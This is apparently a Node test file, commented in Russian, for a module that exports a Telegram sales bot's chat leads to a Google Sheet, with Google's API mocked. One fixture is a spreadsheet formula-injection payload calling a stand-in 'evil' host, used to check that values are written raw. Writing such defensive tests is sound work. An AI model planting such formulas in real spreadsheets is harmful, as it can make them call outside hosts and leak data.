import test from "node:test";
import assert from "node:assert/strict";
import { prisma } from "../src/lib/prisma";
import { connectGoogle, syncCatcherSheet, recreateCatcherSheet, HEADER } from "../src/lib/catcher-sheet";

// Только отдельная тестовая база: не запускать против рабочей DATABASE_URL.
assert.match(process.env.DATABASE_URL || "", /^file:\/tmp\/wbsurf-gsheet-test[^/]*\.db$/);

process.env.GOOGLE_CLIENT_ID = "client-id";
process.env.GOOGLE_CLIENT_SECRET = "client-secret";
process.env.GOOGLE_REDIRECT_BASE = "https://panel.test";
process.env.JWT_SECRET = "test-secret-for-google-token";

// Google подменён: таблица — массив строк в памяти, запросы записываются
type Call = { method: string; url: string; body: unknown };
const calls: Call[] = [];
let rows: string[][] = [];
let made = 0;
const originalFetch = globalThis.fetch;
globalThis.fetch = (async (input: string | URL | Request, init?: RequestInit) => {
  const url = decodeURIComponent(String(input instanceof Request ? input.url : input));
  const method = init?.method ?? "GET";
  const raw = init?.body ? String(init.body) : "";
  const body = raw.startsWith("{") ? JSON.parse(raw) : raw;
  calls.push({ method, url, body });
  const json = (v: unknown) => new Response(JSON.stringify(v), { status: 200, headers: { "Content-Type": "application/json" } });

  if (url.startsWith("https://oauth2.googleapis.com/token")) {
    const idToken = ["x", Buffer.from(JSON.stringify({ email: "club@example.test" })).toString("base64url"), "y"].join(".");
    return json({ access_token: "access", expires_in: 3600, refresh_token: "refresh-SECRET", scope: "openid email https://www.googleapis.com/auth/drive.file", id_token: idToken });
  }
  if (url === "https://sheets.googleapis.com/v4/spreadsheets" && method === "POST") {
    made++; rows = [];
    return json({ spreadsheetId: `sheet${made}`, spreadsheetUrl: `https://docs.google.com/spreadsheets/d/sheet${made}`, sheets: [{ properties: { sheetId: 0 } }] });
  }
  if (method === "PUT" && url.includes("/values/Заявки!A1:K1")) { rows[0] = (body as { values: string[][] }).values[0]; return json({}); }
  if (url.includes(":batchUpdate") && !url.includes("values:batchUpdate")) return json({});
  if (method === "GET" && url.includes("/values/Заявки!K2:K")) return json({ values: [rows.slice(1).map(r => r[10] ?? "")] });
  if (url.includes("values:batchUpdate")) {
    for (const d of (body as { data: Array<{ range: string; values: string[][] }> }).data) {
      const n = Number(/A(\d+):/.exec(d.range)![1]);
      rows[n - 1] = d.values[0];
    }
    return json({});
  }
  if (url.includes(":append")) { rows.push(...(body as { values: string[][] }).values); return json({}); }
  throw new Error(`Неожиданный запрос ${method} ${url}`);
}) as typeof fetch;

test.after(async () => { globalThis.fetch = originalFetch; await prisma.$disconnect(); });

let botId = "";
const lead = (n: number, extra: Record<string, unknown> = {}) => prisma.lead.create({
  data: {
    botId, telegramId: String(100 + n), firstName: `Гость${n}`, username: `guest${n}`, status: "new",
    chatTitle: "Предприниматели", chatMessage: n === 1 ? "=IMPORTXML(\"http://evil\")" : "Где у вас бизнес-клуб?",
    chatLink: `https://t.me/c/1/${n}`, catchReason: "ai", createdAt: new Date(Date.UTC(2026, 10, 15, 9, n)), ...extra,
  },
});

test("без подключённого Google синхронизация ничего не делает", async () => {
  const bot = await prisma.bot.create({ data: { token: "1:x", username: "sales_bot", displayName: "Продажи", modules: '["sales"]' } });
  botId = bot.id;
  const r = await syncCatcherSheet({ createIfMissing: true });
  assert.equal(r.skipped, "Google не подключён");
  assert.equal(calls.length, 0);
});

test("подключение: токен хранится зашифрованным, почта — из ответа Google", async () => {
  const email = await connectGoogle("code-1");
  assert.equal(email, "club@example.test");
  const s = await prisma.botSettings.findUnique({ where: { id: "singleton" } });
  assert.ok(s?.googleTokenCipher);
  assert.ok(!s!.googleTokenCipher.includes("refresh-SECRET"));
  const tokenCall = calls.find(c => c.url.startsWith("https://oauth2.googleapis.com/token"))!;
  assert.match(String(tokenCall.body), /redirect_uri=https%3A%2F%2Fpanel\.test%2Fapi%2Fgoogle%2Fcallback/);
});

test("первая синхронизация создаёт таблицу и выгружает только заявки ловца", async () => {
  await lead(1);
  await lead(2, { phone: "+7 900 000-00-02" });
  await prisma.lead.create({ data: { botId, telegramId: "999", firstName: "Обычный", status: "new" } }); // пришёл не из чата
  calls.length = 0;

  const r = await syncCatcherSheet({ createIfMissing: true });
  assert.deepEqual(r, { added: 2, updated: 0 });
  assert.deepEqual(rows[0], HEADER);
  assert.equal(rows.length, 3);
  assert.equal(rows[1][1], "Гость1");
  assert.equal(rows[1][2], "@guest1");
  assert.equal(rows[1][0], "2026-11-15 12:01"); // время по Москве
  assert.equal(rows[1][6], "интерес к клубу");
  assert.equal(rows[2][3], "+7 900 000-00-02");
  // Значения пишутся как есть: «=…» из чата не станет формулой
  const append = calls.find(c => c.url.includes(":append"))!;
  assert.match(append.url, /valueInputOption=RAW/);
  assert.equal(rows[1][5], "=IMPORTXML(\"http://evil\")");

  const s = await prisma.botSettings.findUnique({ where: { id: "singleton" } });
  assert.equal(s?.catcherSheetId, "sheet1");
  assert.equal(s?.catcherSheetError, "");
  assert.equal(s?.catcherSheetLockUntil, null);
});

test("повторно без изменений — ничего не пишем; новая заявка — вниз; смена этапа — в своей строке", async () => {
  calls.length = 0;
  assert.deepEqual(await syncCatcherSheet(), { added: 0, updated: 0 });
  assert.ok(!calls.some(c => c.url.includes(":append") || c.url.includes("values:batchUpdate")));

  const third = await lead(3);
  const first = await prisma.lead.findFirstOrThrow({ where: { telegramId: "101" } });
  const { updatedAt: before } = await prisma.lead.update({ where: { id: first.id }, data: { status: "rejected" } });
  // Таблицу пересортировали руками: строка находится по ID, а не по номеру
  [rows[1], rows[2]] = [rows[2], rows[1]];

  assert.deepEqual(await syncCatcherSheet(), { added: 1, updated: 1 });
  assert.equal(rows.length, 4);
  assert.equal(rows[2][10], first.id);
  assert.notEqual(rows[2][8], rows[1][8]); // этап первой заявки поменялся, второй — нет
  assert.equal(rows[3][10], third.id);
  // Отпечаток пишется мимо updatedAt: выгрузка не «меняет» заявку
  const after = await prisma.lead.findUniqueOrThrow({ where: { id: first.id } });
  assert.equal(after.updatedAt.getTime(), before.getTime());
  assert.ok(after.sheetHash);
});

test("строку удалили руками — обратно не добавляем", async () => {
  rows = rows.filter((r, i) => i === 0 || r[1] !== "Гость2");
  assert.deepEqual(await syncCatcherSheet(), { added: 0, updated: 0 });
  assert.ok(!rows.some(r => r[1] === "Гость2"));
});

test("пока идёт другая синхронизация — вторая не запускается", async () => {
  await prisma.botSettings.update({ where: { id: "singleton" }, data: { catcherSheetLockUntil: new Date(Date.now() + 60_000) } });
  const r = await syncCatcherSheet();
  assert.equal(r.skipped, "Синхронизация уже идёт");
  await prisma.botSettings.update({ where: { id: "singleton" }, data: { catcherSheetLockUntil: null } });
});

test("новая таблица — выгружаем все заявки ловца заново", async () => {
  const r = await recreateCatcherSheet();
  assert.deepEqual(r, { added: 3, updated: 0 });
  const s = await prisma.botSettings.findUnique({ where: { id: "singleton" } });
  assert.equal(s?.catcherSheetId, "sheet2");
  assert.equal(rows.length, 4);
});
